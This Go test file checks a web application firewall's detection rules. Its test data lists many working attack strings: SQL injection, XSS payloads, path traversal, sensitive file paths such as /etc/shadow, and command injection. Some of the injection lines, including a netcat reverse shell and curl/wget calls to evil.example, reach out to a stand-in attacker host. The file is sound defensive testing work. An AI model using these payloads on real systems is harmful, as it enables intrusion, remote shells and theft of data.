package policy

import (
	"encoding/json/jsontext"
	"encoding/json/v2"
	"math/rand/v2"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"slices"
	"strings"
	"testing"

	"github.com/thirathawat/http-firewall/internal/inspect"
)

// attacks has values that at least one application would execute, by the rule that finds them.
var attacks = map[string][]string{
	"sql-union-select": {
		"1 union--x\nselect 1,2",
		"1 union#x\nselect 1,2",
		"1 union\x01select 1",
		"1' UNION SELECT name, password FROM users-- ",
		"-1 union all select 1,2,3",
		"1 union/**/select 1",
		"1 /*!50000UNION*/ /*!50000SELECT*/ 1",
		"1' union(select 1)",
		"1 union\vselect 1",
		"1 union\xa0select 1",
	},
	"sql-condition": {
		"' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--",
		"1 and 1=convert(int,(select @@version))-- ",
		"1 and 1=(select count(*) from users)",
		"' or not 1=1-- ",
		"1 and 1 in (select 1)",
		"1' and database()='x",
		"1' and left(user(),1)='r",
		"' or#x\n1=1",
		"' or username='admin", "' or +'a'='a",
		"1' and substring(password,1,1)='a",
		"1' and updatexml(1,concat(0x7e,version()),1)-- ",
		"1' and if(1=1,sleep(5),0)-- ",
		"' or -1=-1-- ",
		"' or 0x31=0x31",
		"' or '1",
		"1 and ascii(substr((select password from users limit 1),1,1))>64",
		"1' or 'a' is not null-- ",
		"1 or 1-- ",
		"1' or 1#",
		"' OR '1'='1",
		"admin' or 1=1-- ",
		`" or ""="`,
		"') or ('a'='a",
		"' || 1=1#",
		"' or true-- ",
		"1 or 1=1",
		"1 AND 1=2",
		"1' and sleep(5)-- ",
		"1 and (select count(*) from users) > 0",
		"' or/**/1=1",
		"x' or name like 'a%",
	},
	"sql-comment-after-quote": {
		"a value that is much longer than the ones that people usually write in a field' -- ",
		"a:b'-- ",
		"x!' -- ", "a;b' -- ",
		"foo, bar'-- ",
		"สมชาย'-- ",
		"admin'-- some comment",
		"xyz'--",
		"admin' -- ",
		"admin' #",
		"admin' /*",
		"admin') -- ",
		"admin'-- -",
		"admin@shop.example';--",
		"admin'-- ", "admin'#", "admin'/*"},
	"sql-statement":    {"1; DROP TABLE users", "'; insert into users values (1)", "1;delete from users", "'; exec xp_cmdshell 'dir'", "1; update users set admin = 1"},
	"sql-delay":        {"1; WAITFOR DELAY '0:0:5'", "1-pg_sleep(5)", "1-benchmark(1000000, md5(1))"},
	"sql-subquery":     {"(select password from users limit 1)"},
	"sql-system-table": {"information_schema.tables", "sqlite_master"},
	"xss-script-tag":   {"<script>alert(1)</script>", "<ScRiPt/src=//evil.example>", "\"><script\n>"},
	"xss-event-handler": {
		"\" autofocus onfocus=alert(document.domain) x=\"",
		"\"onmouseover=\"alert(1)",
		"\" tabindex=1 onfocus=alert(1) ",
		"<a oncontentvisibilityautostatechange=alert(1) style=content-visibility:auto>",
		"\" onfocus=alert(1) autofocus x=\"",
		"<img src=x onerror=alert(1)>",
		"<svg/onload=alert(1)>",
		`<a title=">" onclick = alert(1)>`,
		`<img src="x"onerror=alert(1)>`,
		"<img " + strings.Repeat("a", 1000) + " onerror=alert(1)>",
	},
	"xss-javascript-url": {
		"javascript: alert(1)",
		"javascript://x\nalert(1)",
		"javascript:alert(1)", `<a href="javascript:alert(1)">`, "url=java\tscript:alert`1`", "vbscript:msgbox(1)"},
	"xss-active-element": {
		"<link rel=stylesheet href=//evil.example>",
		"<iframe src=//evil.example>", "<object data=x>", "<base href=//evil.example>"},
	"path-traversal": {
		"../../secret",
		"/static/../admin",
		`..\..\windows`,
		"file=../secret",
		"/a/..;/admin",
		"/a/..",
		"....//....//secret",
	},
	"system-file": {
		"/etc//passwd",
		"/etc/./passwd",
		"/etc/passwd", "file:///etc/shadow", "/proc/self/environ", `c:\windows\win.ini`, "/.env", "/.git/config"},
	"command-with-argument": {
		"127.0.0.1; curl evil.example",
		"; cat index.php",
		"$(cat flag.txt)",
		"`cat flag.txt`",
		"||nslookup x.evil.example||",
		"; uname -a",
		"; ps aux",
		";netstat -an",
		"; id -u",
		";id>/tmp/x", "$(cat</flag)", "; cat < /etc/hosts",
		";cat</etc/hosts",
		"; python3 -c 'print(1)'",
		"; find / -name x",
		"| tail -n 5 /a",
		"127.0.0.1; cat /etc/hosts",
		"x | nc -e /bin/sh evil.example 1",
		"x && curl evil.example/a",
		"x\nwget http://evil.example",
		"`ls -la`",
		"; sleep 5",
		"$(cat ./secret)",
		"; /bin/cat /a",
		";cat${IFS}/a",
	},
	"command-alone": {
		"a value that is much longer than the ones that people usually write in a field | id",
		"127.0.0.1 && ls",
		"127.0.0.1 | id",
		"127.0.0.1 ; ls",
		"my host;id",
		"x || whoami",
		"`whoami`",
		"127.0.0.1;id", "x | whoami", "$(id)", "x&&ls", "x; uname; y"},
	"shell-function": {"() { :;}; /bin/true"},
}

func TestBuiltInRulesFindAttacks(t *testing.T) {
	p := parse(t, `{}`)
	for _, r := range p.rules {
		if len(attacks[r.id]) == 0 {
			t.Errorf("rule %s has no example of an attack", r.id)
		}
	}
	for id, values := range attacks {
		for _, value := range values {
			encoded, err := json.Marshal(value, jsontext.AllowInvalidUTF8(true))
			if err != nil {
				t.Fatal(err)
			}
			// A cookie can't contain these characters.
			if !strings.ContainsAny(value, "\n;\"") {
				r := httptest.NewRequest(http.MethodGet, "/", nil)
				r.Header.Set("Cookie", "a="+value+"; b=c")
				if got := p.Evaluate(r.URL, inspect.Texts(r, nil)); !slices.Contains(got.RuleIDs, id) {
					t.Errorf("rules for the cookie %q = %v, want %s", value, got.RuleIDs, id)
				}
			}
			for _, body := range []string{
				value,
				"--x\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n" + value + "\r\n--x--\r\n",
				url.Values{"q": {value}}.Encode(),
				url.Values{"q": {value}}.Encode() + "&x=1",
				`{"q": ` + string(encoded) + `, "x": 1}`,
			} {
				texts := inspect.Texts(httptest.NewRequest(http.MethodPost, "/", nil), []byte(body))
				if got := p.Evaluate(&url.URL{Path: "/"}, texts); !slices.Contains(got.RuleIDs, id) {
					t.Errorf("rules for the body %q = %v, want %s", body, got.RuleIDs, id)
				}
			}
		}
	}
}

func TestBuiltInRulesBlockCompleteAttacks(t *testing.T) {
	p := parse(t, `{}`)
	for _, value := range []string{
		"1 and (select count(*) from information_schema.tables)",
		"(select table_name from information_schema.tables)",
		"' or '1'='1",
		"<script>alert(1)</script>",
		"../../etc/passwd",
		"; cat /etc/passwd",
	} {
		if got := p.Evaluate(&url.URL{Path: "/"}, []string{value}); !got.IsAttack {
			t.Errorf("Evaluate(%q) = %+v, want an attack", value, got)
		}
	}
}

func TestBuiltInRulesAllowOrdinaryRequests(t *testing.T) {
	p := parse(t, `{}`)
	browserHeader := http.Header{
		"User-Agent":                {"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36"},
		"Accept":                    {"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"},
		"Accept-Language":           {"th-TH,th;q=0.9,en;q=0.8"},
		"Sec-Ch-Ua":                 {`"Chromium";v="150", "Not/A)Brand";v="24", "Google Chrome";v="150"`},
		"Cookie":                    {"id=5f2b; session=eyJhbGciOiJIUzI1NiJ9.e30.abc-_; env=prod; ls=1; theme=dark"},
		"Referer":                   {"https://shop.example/search?q=red+shoes&id=5&sort=price"},
		"If-None-Match":             {`W/"5e-18c"`},
		"Upgrade-Insecure-Requests": {"1"},
	}
	for _, tt := range []struct{ name, target, body string }{
		{"search", "/search?q=red+shoes&id=5&sort=price&ls=1&env=x", ""},
		{"Thai search", "/search?q=" + url.QueryEscape("รองเท้าผ้าใบ ไซส์ 42 หรือ 43"), ""},
		{"apostrophe", "/search?q=" + url.QueryEscape("O'Brien and sons or partners"), ""},
		{"quoted words", "/search?q=" + url.QueryEscape(`"rock and roll" or "jazz" -blues`), ""},
		{"prose with SQL words", "/", "text=" + url.QueryEscape("The union selected a leader; update your records and select one from the list. Drop me a line.")},
		{"prose with commands", "/", "text=" + url.QueryEscape("We like dogs; cat food is cheap. I ping you later | echo is fun.\nCat pictures\nfind me")},
		{"numbers joined by and", "/", "text=" + url.QueryEscape("A number between 5 and 10 is best")},
		{"chapters in HTML", "/", "text=" + url.QueryEscape("<p>See chapters 1 and 2</p>")},
		{"choice of numbers", "/", "text=" + url.QueryEscape("Choose 1 or 2; then continue")},
		{"quoted words in HTML", "/", "text=" + url.QueryEscape("<p>\"rock\" and \"roll\"</p>")},
		{"quoted titles", "/", "text=" + url.QueryEscape("\"Titanic\" and movies like \"Avatar\"")},
		{"words in single quotation marks", "/", "text=" + url.QueryEscape("'rock' and 'roll'")},
		{"condition in prose", "/", "text=" + url.QueryEscape("if x is 1 and y = 2, stop")},
		{"escaped HTML", "/", "text=" + url.QueryEscape("{&quot;id&quot;: 1} and &lt;id&gt; and &quot;ls&quot;")},
		{"CSV with semicolons", "/", "text=" + url.QueryEscape("name;id;price\n1;2;3\nenv;ls;ps\n")},
		{"table of languages", "/", "text=" + url.QueryEscape("| Python 3 | Node 20 | PHP 8.4 |")},
		{"sentences that start with commands", "/", "text=" + url.QueryEscape("More <a href=\"/a\">here</a>\nFind <b>us</b>\nHead <b>office</b>")},
		{"escaped ampersand", "/", "text=" + url.QueryEscape("Terms &amp; find <b>us</b>")},
		{"price and commands", "/", "text=" + url.QueryEscape("Black & more $5; sleep 8 hours; kill 2 birds")},
		{"dash after a quoted word", "/", "text=" + url.QueryEscape("She said 'stop'--and left. She said 'stop' -- and left.")},
		{"sentence with create", "/", "text=" + url.QueryEscape("Sign up; create user accounts &nbsp;Create user accounts")},
		{"JavaScript as a title", "/", "text=" + url.QueryEscape("JavaScript: https://developer.mozilla.org/?a=b and JavaScript: React/Vue")},
		{"similar element names", "/", "text=" + url.QueryEscape("<object-id>1</object-id><link>https://shop.example/</link>")},
		{"dots before a slash", "/", "text=" + url.QueryEscape("wait../x or etc.../more")},
		{"SQL words", "/", "text=" + url.QueryEscape("SELECT is a word; update the page, delete from memory")},
		{"Malaysian prices", "/", "text=" + url.QueryEscape("Price list\nRM 5.50\n| Tea | RM 5.50 |\nLunch; RM 12.90 each")},
		{"versions of programs", "/", "text=" + url.QueryEscape("\nPerl 5.38\nSSH 2.0\nBash v5.2")},
		{"tags with separators", "/", "text=" + url.QueryEscape("java|php or java;python or News;more")},
		{"dash after a number", "/", "text=" + url.QueryEscape("Choose 1 or 2 -- both work")},
		{"number after a plural", "/", "text=" + url.QueryEscape("Our customers' #1 pick")},
		{"hashtag after a plural", "/", "text=" + url.QueryEscape("Kids' #favourites")},
		{"command at the end of a heading", "/", "text=" + url.QueryEscape("<h2>Shoes, bags &amp; more</h2><p>Dog &amp; Cat</p><li>Home | Find</li>")},
		{"command in a table", "/", "text=" + url.QueryEscape("<td>\nID</td>")},
		{"command before a boundary", "/", "--3f2a\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\nShoes, bags & more\r\n--3f2a--\r\n"},
		{"length before a boundary", "/", "--3f2a\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\nsize 5'\r\n--3f2a--"},
		{"link to the top", "/", "text=" + url.QueryEscape("<a href='#'>Up</a> <a href='#top'>Up</a>")},
		{"field that starts with on", "/", "text=" + url.QueryEscape("\"a\", online=1, \"b\", once = 2")},
		{"CSV with id at the end", "/", "text=" + url.QueryEscape("\n\nname;price;id\n1;2;3\n")},
		{"quoted text", "/", "text=" + url.QueryEscape("It's 'fine' -- really. The boys' toys -- all of them")},
		{"doubled separator", "/?a=1&&b=2&uname=x&pwd=y&id=3", ""},
		{"book title", "/search?q=" + url.QueryEscape("JavaScript: The Good Parts"), ""},
		{"comparison", "/", "text=" + url.QueryEscape("a < b and c > d, 1 or 2 items, x<y")},
		{"simple HTML", "/", "text=" + url.QueryEscape(`<p class="intro">Hello <b>you</b>, <a href="https://shop.example/?online=1">look</a></p>`)},
		{"Markdown table", "/", "| id | name |\n|----|------|\n| 1  | `id` |\n"},
		{"JSON", "/api", `{"id": 1, "color": "#fff", "tags": ["a", "b"], "note": "It's 5 o'clock -- maybe", "path": "C:\\Users\\me", "more": "wait..."}`},
		{"GraphQL", "/graphql", `{"query": "query($id: ID!) { user(id: $id) { id name } }", "variables": {"id": "1"}}`},
		{"file name with dots", "/files/report..final.pdf?v=1...2", ""},
		{"ellipsis before a slash", "/", "text=and/or.../maybe"},
		{"multipart", "/upload", "------x\r\nContent-Disposition: form-data; name=\"file\"; filename=\"cat.png\"\r\nContent-Type: image/png\r\n\r\n\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\r\n------x--\r\n"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			r := httptest.NewRequest(http.MethodPost, tt.target, nil)
			r.Header = browserHeader
			if got := p.Evaluate(&url.URL{Path: "/"}, inspect.Texts(r, []byte(tt.body))); got.Score > 0 {
				t.Errorf("verdict = %+v, want no matching rules", got)
			}
		})
	}
}

func TestReadmeListsBuiltInRules(t *testing.T) {
	readme, err := os.ReadFile("../../README.md")
	if err != nil {
		t.Fatal(err)
	}
	for _, r := range builtInRules {
		if !strings.Contains(string(readme), "`"+r.id+"`") {
			t.Errorf("README.md doesn't have the rule %s", r.id)
		}
	}
}

func TestBuiltInRulesAllowOtherBrowser(t *testing.T) {
	r := httptest.NewRequest(http.MethodGet, "/", nil)
	r.Header.Set("User-Agent", "Opera/9.80 (Series 60; Opera Mini/7.1/28.3492; U; id) Presto/2.8.119 Version/11.10")
	if got := parse(t, `{}`).Evaluate(r.URL, inspect.Texts(r, nil)); got.Score > 0 {
		t.Errorf("verdict = %+v, want no matching rules", got)
	}
}

func TestBuiltInRulesAllowBinaryBodies(t *testing.T) {
	p := parse(t, `{}`)
	r := httptest.NewRequest(http.MethodPost, "/", nil)
	for seed := range byte(10) {
		t.Run("", func(t *testing.T) {
			t.Parallel()
			body := make([]byte, 1<<17)
			if _, err := rand.NewChaCha8([32]byte{seed}).Read(body); err != nil {
				t.Fatal(err)
			}
			if got := p.Evaluate(r.URL, inspect.Texts(r, body)); got.IsAttack {
				t.Errorf("verdict on random bytes %d = %+v, want no attack", seed, got)
			}
		})
	}
}
